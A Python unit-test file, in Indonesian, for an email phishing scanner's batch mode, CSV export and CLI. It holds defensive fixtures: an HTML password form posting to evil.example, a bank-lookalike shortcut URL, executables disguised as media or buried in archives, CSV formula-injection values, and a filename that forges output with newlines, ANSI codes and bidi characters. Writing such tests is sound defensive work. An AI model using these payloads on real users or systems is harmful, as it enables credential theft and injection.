"""Unit test batch folder, ekspor CSV, dan CLI batch (Day-4).

Termasuk regresi audit sore+malam 19 Des 2026 (ekstensi berbahaya
baru, program/HTML menyamar, isi tar, zip bersarang, arsip tak
terbaca) dan audit pagi 20 Des 2026 (injeksi ANSI/newline/bidi di
keluaran teks, CSV diawali NBSP) persis contohnya, plus penjagaan
false-positive: PNG asli, tar/zip bersih, zip kosong sah, dan
subjek Bahasa Indonesia biasa tetap bersih/tidak berubah.
"""

import base64
import contextlib
import csv
import io
import json
import os
import tarfile
import tempfile
import unittest
import zipfile

from saringsurel.batch import (kumpulkan_berkas, periksa_folder,
                               sel_csv_aman, tampil_batch, tulis_csv)
from saringsurel.cli import main, tampil_teks
from saringsurel.lampiran import analisis_lampiran
from saringsurel.parser import parse_bytes

PNG = b"\x89PNG\r\n\x1a\n" + b"\x00" * 32
FORM_PASSWORD = b'<html><form action="https://evil.example/ambil">' \
                b'<input type="password"></form></html>'
AKAR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def buat_zip(isi):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as arsip:
        for nama, data in isi.items():
            arsip.writestr(nama, data)
    return buf.getvalue()


def buat_tar(isi):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as arsip:
        for nama, data in isi.items():
            info = tarfile.TarInfo(nama)
            info.size = len(data)
            arsip.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def eml_lampiran(nama, tipe, data):
    header = ('Content-Type: %s; name="%s"\r\n'
              'Content-Disposition: attachment; filename="%s"\r\n'
              "Content-Transfer-Encoding: base64" % (tipe, nama, nama))
    potongan = ["From: Seseorang <seseorang@example.com>",
                "To: nasabah@example.com", "Subject: Info",
                "MIME-Version: 1.0",
                'Content-Type: multipart/mixed; boundary="BATAS"', "",
                "--BATAS", "Content-Type: text/plain; charset=utf-8",
                "", "Halo.", "--BATAS", header, "",
                base64.encodebytes(data).decode("ascii"),
                "--BATAS--", ""]
    return parse_bytes("\r\n".join(potongan).encode("utf-8"))


def kode(temuan):
    return {t.kode: t for t in temuan}


def contoh(nama):
    with open(os.path.join(AKAR, "contoh", nama),
              encoding="utf-8") as berkas:
        return berkas.read()


class TestRegresiAudit19Des(unittest.TestCase):
    def test_ekstensi_berbahaya_baru(self):
        for ekst in ("xll", "one", "chm", "iqy", "slk", "vhd", "vhdx",
                     "library-ms", "search-ms", "msix", "appx",
                     "appxbundle", "psm1", "psd1"):
            nama = "berkas.%s" % ekst
            temuan = kode(analisis_lampiran(
                eml_lampiran(nama, "application/octet-stream", b"isi")))
            self.assertEqual(temuan["lampiran-berbahaya"].tingkat,
                             "tinggi", nama)

    def test_xlsb_makro(self):
        temuan = kode(analisis_lampiran(eml_lampiran(
            "data.xlsb", "application/octet-stream", b"PK\x03\x04")))
        self.assertEqual(temuan["lampiran-makro"].tingkat, "tinggi")

    def test_program_menyamar_magic(self):
        for data in (b"MZ" + b"\x00" * 32, b"\x7fELF" + b"\x00" * 32):
            temuan = kode(analisis_lampiran(
                eml_lampiran("video.mp4", "video/mp4", data)))
            self.assertEqual(temuan["lampiran-isi-program"].tingkat,
                             "tinggi")

    def test_png_asli_bersih_dan_form_password_tinggi(self):
        bersih = eml_lampiran("gambar.png", "image/png", PNG)
        self.assertEqual(analisis_lampiran(bersih), [])
        menyamar = eml_lampiran("gambar.png", "image/png",
                                FORM_PASSWORD)
        temuan = kode(analisis_lampiran(menyamar))
        self.assertEqual(temuan["lampiran-html-berbahaya"].tingkat,
                         "tinggi")

    def test_mhtml_mht_form_password_tinggi(self):
        for nama in ("halaman.mhtml", "halaman.mht"):
            temuan = kode(analisis_lampiran(eml_lampiran(
                nama, "application/octet-stream", FORM_PASSWORD)))
            self.assertEqual(temuan["lampiran-html-berbahaya"].tingkat,
                             "tinggi", nama)

    def test_website_lookalike_tinggi(self):
        temuan = kode(analisis_lampiran(eml_lampiran(
            "klik.website", "application/octet-stream",
            b"[InternetShortcut]\r\n"
            b"URL=https://bca-aman.example/login\r\n")))
        self.assertEqual(temuan["lampiran-pintasan"].tingkat, "tinggi")

    def test_tar_berisi_exe_dan_tar_bersih(self):
        berbahaya = eml_lampiran(
            "dokumen.tar", "application/x-tar",
            buat_tar({"klik.exe": b"MZ", "catatan.txt": b"halo"}))
        temuan = kode(analisis_lampiran(berbahaya))
        self.assertEqual(
            temuan["lampiran-arsip-berisi-program"].tingkat, "tinggi")
        bersih = eml_lampiran(
            "dokumen.tar", "application/x-tar",
            buat_tar({"catatan.txt": b"halo"}))
        self.assertEqual(analisis_lampiran(bersih), [])

    def test_zip_bersarang(self):
        berbahaya = eml_lampiran(
            "arsip.zip", "application/zip",
            buat_zip({"dalam.zip": buat_zip({"klik.exe": b"MZ"})}))
        temuan = kode(analisis_lampiran(berbahaya))
        self.assertEqual(
            temuan["lampiran-arsip-berisi-program"].tingkat, "tinggi")
        bersih = eml_lampiran(
            "arsip.zip", "application/zip",
            buat_zip({"dalam.zip": buat_zip({"catatan.txt": "halo"})}))
        self.assertEqual(analisis_lampiran(bersih), [])

    def test_rar_7z_rendah_tidak_terbaca(self):
        for nama, data in (("arsip.rar", b"Rar!" + b"\x00" * 20),
                           ("arsip.7z", b"7z\xbc\xaf\x27\x1c"
                            + b"\x00" * 20)):
            temuan = kode(analisis_lampiran(eml_lampiran(
                nama, "application/octet-stream", data)))
            self.assertEqual(
                temuan["lampiran-arsip-tidak-terbaca"].tingkat,
                "rendah", nama)

    def test_zip_rusak_rendah_zip_kosong_bersih(self):
        rusak = eml_lampiran("arsip.zip", "application/zip",
                             b"PK\x03\x04rusak")
        temuan = kode(analisis_lampiran(rusak))
        self.assertEqual(temuan["lampiran-arsip-tidak-terbaca"].tingkat,
                         "rendah")
        kosong = eml_lampiran("arsip.zip", "application/zip",
                              buat_zip({}))
        self.assertEqual(analisis_lampiran(kosong), [])


class FolderSementara(unittest.TestCase):
    def setUp(self):
        self.folder = tempfile.TemporaryDirectory()
        self.addCleanup(self.folder.cleanup)

    def tulis(self, nama, isi, folder=None):
        path = os.path.join(folder or self.folder.name, nama)
        with open(path, "w", encoding="utf-8", newline="") as berkas:
            berkas.write(isi)
        return path

    def jalankan(self, argv):
        keluar, galat = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(keluar), \
                contextlib.redirect_stderr(galat):
            kode_keluar = main(argv)
        return kode_keluar, keluar.getvalue(), galat.getvalue()


class TestBatch(FolderSementara):
    def test_batch_campuran(self):
        # Urutan tulis sengaja acak; hasil harus urut nama.
        self.tulis("b-phishing.eml", contoh("phishing-bca.eml"))
        self.tulis("a-resmi.EML", contoh("resmi-bca.eml"))
        self.tulis("c-rusak.eml", "ini bukan email\r\n")
        self.tulis("d-catatan.txt", contoh("resmi-bca.eml"))
        sub = os.path.join(self.folder.name, "sub")
        os.mkdir(sub)
        self.tulis("e-di-subfolder.eml", contoh("resmi-bca.eml"),
                   folder=sub)
        luar = tempfile.TemporaryDirectory()
        self.addCleanup(luar.cleanup)
        target = self.tulis("target.eml", contoh("resmi-bca.eml"),
                            folder=luar.name)
        os.symlink(target,
                   os.path.join(self.folder.name, "f-symlink.eml"))

        berkas, dilewati = kumpulkan_berkas(self.folder.name)
        self.assertEqual([os.path.basename(p) for p in berkas],
                         ["a-resmi.EML", "b-phishing.eml",
                          "c-rusak.eml"])
        self.assertEqual(dilewati, 1)

        baris, dilewati = periksa_folder(self.folder.name)
        self.assertEqual([b["berkas"] for b in baris],
                         ["a-resmi.EML", "b-phishing.eml",
                          "c-rusak.eml"])
        self.assertEqual(baris[0]["status"], "ok")
        self.assertEqual(baris[0]["skor_risiko"], 0)
        self.assertEqual(baris[1]["skor_risiko"], 100)
        self.assertEqual(baris[1]["tingkat_risiko"], "tinggi")
        self.assertEqual(baris[2]["status"], "galat")
        self.assertTrue(baris[2]["galat"])
        self.assertEqual(dilewati, 1)

    def test_folder_tidak_valid(self):
        with self.assertRaises(ValueError):
            kumpulkan_berkas(os.path.join(self.folder.name, "tidak-ada"))


class TestCsv(unittest.TestCase):
    def test_formula_injection(self):
        for nilai in ("=2+5", "+2+5", "-2+5", "@SUM(A1)", "  =2+5",
                      "\t=2+5", "\u00a0=2+5", "\u00a0 @SUM(A1)",
                      "|calc", "%calc"):
            hasil = sel_csv_aman(nilai)
            self.assertTrue(hasil.startswith("'"), repr(nilai))

    def test_teks_sah_tidak_berubah_dan_bidi_dibuang(self):
        self.assertEqual(sel_csv_aman("Pemberitahuan layanan BCA"),
                         "Pemberitahuan layanan BCA")
        self.assertEqual(sel_csv_aman("tagihan\u202efdp.exe"),
                         "tagihanfdp.exe")
        self.assertEqual(sel_csv_aman("halo\x1b[31m"), "halo[31m")

    def test_tulis_csv_quoting_dan_injection(self):
        baris = [{
            "berkas": "a.eml", "pengirim": "=pengirim",
            "subjek": 'Halo, "dunia"', "tanggal": "",
            "skor_risiko": 0, "tingkat_risiko": "rendah",
            "jumlah_temuan": 0, "temuan_tinggi": 0,
            "temuan_sedang": 0, "temuan_rendah": 0, "kode_temuan": "",
            "jumlah_lampiran": 0, "jumlah_tautan": 0,
            "status": "ok", "galat": "",
        }, {
            "berkas": "b.eml", "pengirim": "Seseorang <s@example.com>",
            "subjek": "\u00a0=2+5", "tanggal": "",
            "skor_risiko": "", "tingkat_risiko": "",
            "jumlah_temuan": 0, "temuan_tinggi": 0,
            "temuan_sedang": 0, "temuan_rendah": 0, "kode_temuan": "",
            "jumlah_lampiran": 0, "jumlah_tautan": 0,
            "status": "galat", "galat": "rusak\u202e",
        }]
        tujuan = io.StringIO()
        tulis_csv(baris, tujuan)
        terbaca = list(csv.DictReader(io.StringIO(tujuan.getvalue())))
        self.assertEqual(terbaca[0]["pengirim"], "'=pengirim")
        self.assertEqual(terbaca[0]["subjek"], 'Halo, "dunia"')
        self.assertEqual(terbaca[1]["subjek"], "'\u00a0=2+5")
        self.assertEqual(terbaca[1]["galat"], "rusak")


class TestCliBatch(FolderSementara):
    def test_batch_campuran_exit_1_dan_csv(self):
        self.tulis("a-resmi.eml", contoh("resmi-bca.eml"))
        self.tulis("b-phishing.eml", contoh("phishing-bca.eml"))
        self.tulis("c-rusak.eml", "bukan email\r\n")
        self.tulis("d-catatan.txt", "abaikan")
        csv_path = os.path.join(self.folder.name, "hasil.csv")
        kode_keluar, keluar, _ = self.jalankan(
            ["batch", self.folder.name, "--csv", csv_path])
        self.assertEqual(kode_keluar, 1)
        self.assertIn("Total: 3 berkas diperiksa, 1 risiko tinggi, "
                      "1 galat.", keluar)
        with open(csv_path, encoding="utf-8", newline="") as berkas:
            terbaca = list(csv.DictReader(berkas))
        self.assertEqual([b["berkas"] for b in terbaca],
                         ["a-resmi.eml", "b-phishing.eml",
                          "c-rusak.eml"])
        self.assertEqual(terbaca[0]["skor_risiko"], "0")
        self.assertEqual(terbaca[1]["skor_risiko"], "100")
        self.assertEqual(terbaca[2]["status"], "galat")

    def test_batch_bersih_exit_0_dan_json(self):
        self.tulis("resmi.eml", contoh("resmi-bca.eml"))
        kode_keluar, keluar, _ = self.jalankan(
            ["batch", self.folder.name])
        self.assertEqual(kode_keluar, 0)
        self.assertIn("0 risiko tinggi", keluar)
        kode_keluar, keluar, _ = self.jalankan(
            ["batch", self.folder.name, "--json"])
        self.assertEqual(kode_keluar, 0)
        hasil = json.loads(keluar)
        self.assertEqual(hasil["total"], 1)
        self.assertEqual(hasil["hasil"][0]["skor_risiko"], 0)

    def test_batch_exit_2(self):
        kode_keluar, _, galat = self.jalankan(
            ["batch", self.folder.name])
        self.assertEqual(kode_keluar, 2)
        self.assertIn("Tidak ada berkas .eml", galat)

        kode_keluar, _, galat = self.jalankan(
            ["batch", os.path.join(self.folder.name, "tidak-ada")])
        self.assertEqual(kode_keluar, 2)
        self.assertIn("Folder tidak bisa diperiksa", galat)

        self.tulis("rusak.eml", "bukan email\r\n")
        kode_keluar, keluar, galat = self.jalankan(
            ["batch", self.folder.name])
        self.assertEqual(kode_keluar, 2)
        self.assertIn("GALAT", keluar)
        self.assertIn("Semua berkas gagal", galat)

        # Gagal menulis CSV (tujuan berupa folder) juga exit 2.
        kode_keluar, _, galat = self.jalankan(
            ["batch", self.folder.name, "--csv", self.folder.name])
        self.assertEqual(kode_keluar, 2)
        self.assertIn("Gagal menulis CSV", galat)


class TestRegresiAuditPagi20Des(FolderSementara):
    def test_subjek_ansi_tidak_lolos_teks(self):
        surel = parse_bytes((
            "From: Seseorang <seseorang@example.com>\r\n"
            "Subject: \x1b[31mMerah\x1b[0m\r\n"
            "Content-Type: text/plain; charset=utf-8\r\n\r\n"
            "Halo.\r\n").encode("utf-8"))
        teks = tampil_teks(surel, [], [])
        self.assertNotIn("\x1b", teks)
        self.assertIn("Subjek   : [31mMerah[0m", teks)

    def test_nama_berkas_jahat_tidak_memalsukan_total(self):
        nama = "jahat\nTotal: 0 berkas palsu\x1b[31m\u202e.eml"
        self.tulis(nama, contoh("resmi-bca.eml"))
        baris, dilewati = periksa_folder(self.folder.name)
        teks = tampil_batch(baris, dilewati)
        self.assertNotIn("\x1b", teks)
        self.assertNotIn("\u202e", teks)
        baris_total = [b for b in teks.splitlines()
                       if b.startswith("Total:")]
        self.assertEqual(len(baris_total), 1)
        self.assertTrue(baris_total[0].startswith(
            "Total: 1 berkas diperiksa"))

    def test_json_meng_escape_kontrol(self):
        self.tulis("resmi.eml", contoh("resmi-bca.eml").replace(
            "Subject: Pemberitahuan pemeliharaan layanan terjadwal",
            "Subject: \x1b[31mMerah"))
        kode_keluar, keluar, _ = self.jalankan(
            ["batch", self.folder.name, "--json"])
        self.assertEqual(kode_keluar, 0)
        self.assertNotIn("\x1b", keluar)
        self.assertIn("\\u001b", keluar)
        self.assertEqual(json.loads(keluar)["total"], 1)

    def test_subjek_sah_tidak_berubah(self):
        surel = parse_bytes((
            "From: BCA <halo@bca.co.id>\r\n"
            "Subject: Pemberitahuan pemeliharaan layanan terjadwal\r\n"
            "Content-Type: text/plain; charset=utf-8\r\n\r\n"
            "Halo.\r\n").encode("utf-8"))
        self.assertIn(
            "Subjek   : Pemberitahuan pemeliharaan layanan terjadwal",
            tampil_teks(surel, [], []))


if __name__ == "__main__":
    unittest.main()
